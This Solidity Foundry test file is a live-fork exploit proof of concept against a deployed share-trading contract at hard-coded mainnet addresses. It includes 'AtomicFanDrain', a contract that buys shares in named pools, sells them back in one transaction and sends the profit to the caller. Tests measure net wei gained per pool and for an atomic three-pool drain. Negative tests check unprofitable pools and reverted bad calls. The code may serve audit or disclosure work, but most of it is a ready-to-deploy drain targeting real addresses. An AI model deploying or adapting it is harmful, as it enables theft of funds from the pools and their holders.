// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IFan {
    function buyShares(address) external payable;
    function sellShares(address, uint256) external;
    function getBuyPriceAfterFee(address, uint256) external view returns (uint256);
    function getSellPriceAfterFee(address, uint256) external view returns (uint256);
    function getSellPrice(address, uint256) external view returns (uint256);
    function getBuyPrice(address, uint256) external view returns (uint256);
    function supplyOf(address) external view returns (uint256);
    function getPoolValue(address) external view returns (uint256);
    function balanceOf(address, address) external view returns (uint256);
    function owner() external view returns (address);
    function version() external pure returns (string memory);
}

contract AtomicFanDrain {
    IFan constant FT = IFan(0x53167401aeebFf5677C31E1DDA945628422D7Ed2);
    function drain(address[] calldata subjects, uint256[] calldata buys) external payable {
        for (uint256 i = 0; i < subjects.length; i++) {
            address s = subjects[i];
            for (uint256 k = 0; k < buys[i]; k++) {
                uint256 cost = FT.getBuyPriceAfterFee(s, 1);
                FT.buyShares{value: cost}(s);
            }
            uint256 bal = FT.balanceOf(s, address(this));
            FT.sellShares(s, bal);
        }
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok, "send");
    }
    receive() external payable {}
}

contract EX56LiveForkTest is Test {
    IFan constant FT = IFan(0x53167401aeebFf5677C31E1DDA945628422D7Ed2);
    address constant P1 = 0xd1ECf659e88d0195Dc59B5F888aFa375394642f4;
    address constant P2 = 0x21A9fD1AE8FdC6ac2b794ecb35A8a7D618DEEC38;
    address constant P3 = 0x4B4B306A8a7FFDdaa1808e462f220702c67b8DD6;
    address constant S0 = 0x41bB49a9AB95f7F66f2cE54bcbcdB601FD5Ddd47;
    address constant S1 = 0x2236C95858629771ee2380dd9cDE2E195737969D;
    address constant S2 = 0x0D13ba6032a3206Ef71fef9932319CeDA39b7599;
    address constant S3 = 0x36D2e41636E770bb74406ca875F040a2e0CfC4A9;
    address constant ATT = address(0xA11CE);

    function test_live_state() public {
        emit log_named_uint("contract_balance", address(FT).balance);
        emit log_named_string("version", FT.version());
        emit log_named_uint("owner", uint160(FT.owner()));
        address[6] memory ss = [P1, P2, P3, S0, S1, S2];
        for (uint256 i = 0; i < ss.length; i++) {
            emit log_named_address("subject", ss[i]);
            emit log_named_uint(" supply", FT.supplyOf(ss[i]));
            emit log_named_uint(" value", FT.getPoolValue(ss[i]));
            emit log_named_uint(" buy1", FT.getBuyPriceAfterFee(ss[i], 1));
            emit log_named_uint(" sell1", FT.getSellPriceAfterFee(ss[i], 1));
            emit log_named_uint(" sellPrice1", FT.getSellPrice(ss[i], 1));
        }
    }

    function _roundTrip(address subj, uint256 k, address att) internal returns (int256 net, uint256 gasUsed) {
        vm.deal(att, 1000 ether);
        uint256 start = att.balance;
        vm.startPrank(att, att);
        uint256 g0 = gasleft();
        for (uint256 i = 0; i < k; i++) {
            uint256 cost = FT.getBuyPriceAfterFee(subj, 1);
            FT.buyShares{value: cost}(subj);
        }
        uint256 bal = FT.balanceOf(subj, att);
        FT.sellShares(subj, bal);
        vm.stopPrank();
        gasUsed = g0 - gasleft();
        net = int256(att.balance) - int256(start);
    }

    function test_pools_1_2_3() public {
        uint256 snap = vm.snapshotState();
        (int256 n1, uint256 g1) = _roundTrip(P1, 1, address(0xB001));
        emit log_named_int("P1_net_wei", n1); emit log_named_uint("P1_gas", g1);
        vm.revertToState(snap);
        (int256 n2, uint256 g2) = _roundTrip(P2, 1, address(0xB002));
        emit log_named_int("P2_net_wei", n2); emit log_named_uint("P2_gas", g2);
        vm.revertToState(snap);
        (int256 n3, uint256 g3) = _roundTrip(P3, 2, address(0xB003));
        emit log_named_int("P3_net_wei", n3); emit log_named_uint("P3_gas", g3);
        emit log_named_int("TOTAL_net_wei", n1 + n2 + n3);
    }

    function test_pool3_variants() public {
        for (uint256 k = 1; k <= 5; k++) {
            uint256 snap = vm.snapshotState();
            (int256 n, uint256 g) = _roundTrip(P3, k, address(uint160(0xB100 + k)));
            emit log_named_uint("P3_k", k);
            emit log_named_int("P3_net_wei", n);
            emit log_named_uint("P3_gas", g);
            vm.revertToState(snap);
        }
    }

    function test_atomic_all_three_single_tx() public {
        uint256 gd0 = gasleft();
        AtomicFanDrain d = new AtomicFanDrain();
        emit log_named_uint("DEPLOY_gas", gd0 - gasleft());
        address[] memory subs = new address[](3);
        subs[0] = P1; subs[1] = P2; subs[2] = P3;
        uint256[] memory buys = new uint256[](3);
        buys[0] = 1; buys[1] = 1; buys[2] = 2;
        vm.deal(ATT, 100 ether);
        uint256 start = ATT.balance;
        uint256 g0 = gasleft();
        vm.prank(ATT, ATT);
        d.drain{value: 9.02 ether}(subs, buys);
        uint256 g = g0 - gasleft();
        emit log_named_int("ATOMIC_net_wei", int256(ATT.balance) - int256(start));
        emit log_named_uint("ATOMIC_gas_all", g);
        emit log_named_uint("ATOMIC_dust_left_wei", ATT.balance);
    }

    function test_negative_high_value_pools_no_profit() public {
        address[4] memory ss = [S0, S1, S2, S3];
        for (uint256 i = 0; i < ss.length; i++) {
            uint256 snap = vm.snapshotState();
            (int256 n, ) = _roundTrip(ss[i], 1, address(uint160(0xC000 + i)));
            emit log_named_address("negative_subject", ss[i]);
            emit log_named_int("negative_net_wei", n);
            assertLe(n, 0, "unexpected profit on sampled high-value pool");
            vm.revertToState(snap);
        }
    }

    function test_negative_repeat_after_exploit() public {
        address att = address(0xD001);
        (int256 n1, ) = _roundTrip(P1, 1, att);
        uint256 balBefore = att.balance;
        vm.startPrank(att, att);
        uint256 cost = FT.getBuyPriceAfterFee(P1, 1);
        FT.buyShares{value: cost}(P1);
        FT.sellShares(P1, 1);
        vm.stopPrank();
        int256 n2 = int256(att.balance) - int256(balBefore);
        emit log_named_int("first_net_wei", n1);
        emit log_named_int("repeat_net_wei", n2);
        assertLe(n2, 0, "repeat unexpectedly profitable");
    }

    function test_negative_unauthorized_and_bad_calls_revert() public {
        address u = address(0xBAD);
        vm.deal(u, 10 ether);
        vm.startPrank(u, u);
        // sell with zero shares
        (bool ok, ) = address(FT).call(abi.encodeWithSignature("sellShares(address,uint256)", P1, 1));
        assertFalse(ok, "sell without shares should revert");
        // buy underpay
        (ok, ) = address(FT).call{value: 1 wei}(abi.encodeWithSignature("buyShares(address)", P1));
        assertFalse(ok, "underpay buy should revert");
        // admin path
        (ok, ) = address(FT).call(abi.encodeWithSignature("setProtocolFeePercent(uint256)", 0));
        assertFalse(ok, "admin should revert");
        vm.stopPrank();
        emit log_named_string("negative_bad_calls_reverted", "true");
    }
}
